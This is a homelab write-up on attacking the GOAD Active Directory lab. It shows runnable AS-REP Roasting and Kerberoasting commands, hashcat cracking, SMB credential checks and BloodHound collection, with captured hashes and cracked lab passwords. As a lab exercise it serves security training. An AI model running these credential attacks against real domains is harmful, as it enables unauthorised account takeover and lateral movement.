---
title: Attacking Enumerated Users (GOAD Part 2)
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
## Summary

With a list of valid users from Part 1, I could start attacking their accounts. This post shows how I abused two weaknesses in Active Directory's Kerberos authentication to pull crackable password hashes for domain accounts, then used a cracked account to dig deeper into the domain. **I recovered 4 hashes, cracked 3 of them, and used that access to map the domain with `BloodHound`, a tool that charts attack paths to high-value accounts.**

To outline, in this post I:
1. Harvest credential hashes with AS-REP Roasting and Kerberoasting
2. Crack hashes and check what access they give
3. Map the domain with `BloodHound` using a cracked account
## AS-REP Roasting

AS-REP Roasting targets accounts that have Kerberos *pre-authentication* disabled. Normally, before the domain controller sends back any encrypted data, it makes you prove you know your password. If an account has that check turned off, anyone can request its login data and get back a hash to crack offline, no password needed.

Because this attack only needs usernames, I ran it "blind" against both domains using the user list from Part 1:

```shell
$ impacket-GetNPUsers north.sevenkingdoms.local/ -usersfile users.txt -format hashcat
```

```console
--snip--
[-] User sansa.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:417f55b857fbb55feda0d0347f5a9cb2$2d671ba2f5d4829a1d37a1e19c2af312b0bac3661d98719b646f13d729e70847de48c7c1525a14f93526430f3c56ff584cd661103618c2b61abd091b412
[-] User rickon.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hodor doesn't have UF_DONT_REQUIRE_PREAUTH set
--snip--
```

I then cracked that hash with `hashcat`:

```bash
$ hashcat -m 18200 asrep-hash /usr/share/wordlists/rockyou.txt 
```

```text
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:b3a4d503bf2196817e67349dfa4ebf75555a05280842efff3e9dc3f4446380fbebcfcf5c9a63289299a6e6479f498a2ae4bc77a1b4664480fafc64b8533bc5282672cf4d7e47c149b6e340d7ac5a599743e:iseedeadpeople

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOC...99743e
```

Hash mode `18200` is hashcat's code for AS-REP hashes. It recovered `brandon.stark`'s password from the `rockyou` wordlist in seconds.

## Kerberoasting

Kerberoasting is the counterpart to AS-REP Roasting, with one key difference: it needs a valid account first. Any authenticated domain user can ask the DC for a service ticket for accounts that run a service (these have a "Service Principal Name," or SPN). The ticket comes back encrypted with the *service account's* password hash, which I can crack offline.

Now that I had `brandon.stark`'s password, I used it to request every service ticket in the domain:

```bash
$ impacket-GetUserSPNs -request -dc-ip 192.168.56.11 north.sevenkingdoms.local/brandon.stark:iseedeadpeople
```

```text
$krb5tgs$23$*sansa.stark$NORTH.SEVENKINGDOMS.LOCAL$north...$218e52a3182024f475432e716a193e913b9d9fc3dbef6da80ad10a97...
$krb5tgs$23$*jon.snow$NORTH.SEVENKINGDOMS.LOCAL$north.se...$838b25f6377338665e36e38ee8628a5eff8815eda43f84529754898...
$krb5tgs$23$*sql_svc$NORTH.SEVENKINGDOMS.LOCAL$north.sev...$ba6ed50cd62d7a0c150c8ed7ce1fa3280909f3b406498cbfea4092b...
```

This returned hashes for three service accounts: `sansa.stark`, `jon.snow`, and `sql_svc`. (Note that `sansa.stark` wasn't vulnerable to AS-REP Roasting earlier but is kerberoastable here, since the two attacks rely on different conditions.)

Cracking those hashes revealed two more passwords:
```text
jon.snow:iknownothing
sansa.stark:345ertdfg
```

`sql_svc`'s password wasn't in my wordlist, so it stayed uncracked. Combined with `brandon.stark` from AS-REP Roasting, that's 4 hashes recovered and 3 cracked.

## Checking for Access

With valid credentials I'll test for access to SMB to check the credentials actually work. 

```bash
$ nxc smb 192.168.56.10 192.168.56.11 192.168.56.22 -u jon.snow -p iknownothing
```

```console
--snip--
SMB  192.168.56.11  445  WINTERFELL    [+] north.sevenkingdoms.local\jon.snow:iknownothing
SMB  192.168.56.22  445  CASTELBLACK   [+] north.sevenkingdoms.local\jon.snow:iknownothing
SMB  192.168.56.10  445  KINGSLANDING  [-] sevenkingdoms.local\jon.snow:iknownothing STATUS_LOGON_FAILURE
--snip--
```

The output confirms SMB access to `north.sevenkindoms.local` with `jon.snow`. 

## Valid credentials 

With valid credentials in hand, I could enumerate the domain properly. `BloodHound` collects AD data, including users, groups, and who has permissions over what, and maps it into a graph that reveals attack paths. I ran the collector against both domains:

```bash
$ bloodhound-python -d north.sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc winterfell.north.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

```bash
$ bloodhound-python -d sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc kingslanding.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: north.sevenkingdoms.local
WARNING: Could not find a global catalog server, assuming the primary DC
INFO: Getting TGT for user
INFO: Connecting to LDAP server: winterfell.north.sevenkingdoms.local
INFO: Found 1 domains
INFO: Found 2 domains in the forest
INFO: Found 2 computers
INFO: Connecting to GC LDAP server: winterfell.north.sevenkingdoms.local
INFO: Found 17 users
INFO: Found 51 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 1 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: castelblack.north.sevenkingdoms.local
INFO: Querying computer: winterfell.north.sevenkingdoms.local
INFO: Done in 00M 02S
INFO: Compressing output into 20261214172225_bloodhound.zip
```

The collector pulled 17 users, 51 groups, and the domain's trusts in about two seconds. I loaded the resulting zip into the BloodHound GUI to explore it.

In the following labs, I will focus on two things:
- **ACLs (Access Control Lists):** the permissions that say who can modify, reset, or take over another account or group. A low-privilege user with the right to reset an admin's password is a direct path up.
- **Delegation:** a Kerberos feature that lets one account act on behalf of others. Misconfigured, it can let an attacker impersonate high-value users.

Both are common ways to turn a cracked low-level account into domain-wide access, and the graph also gives a useful overview of the environment as a whole.
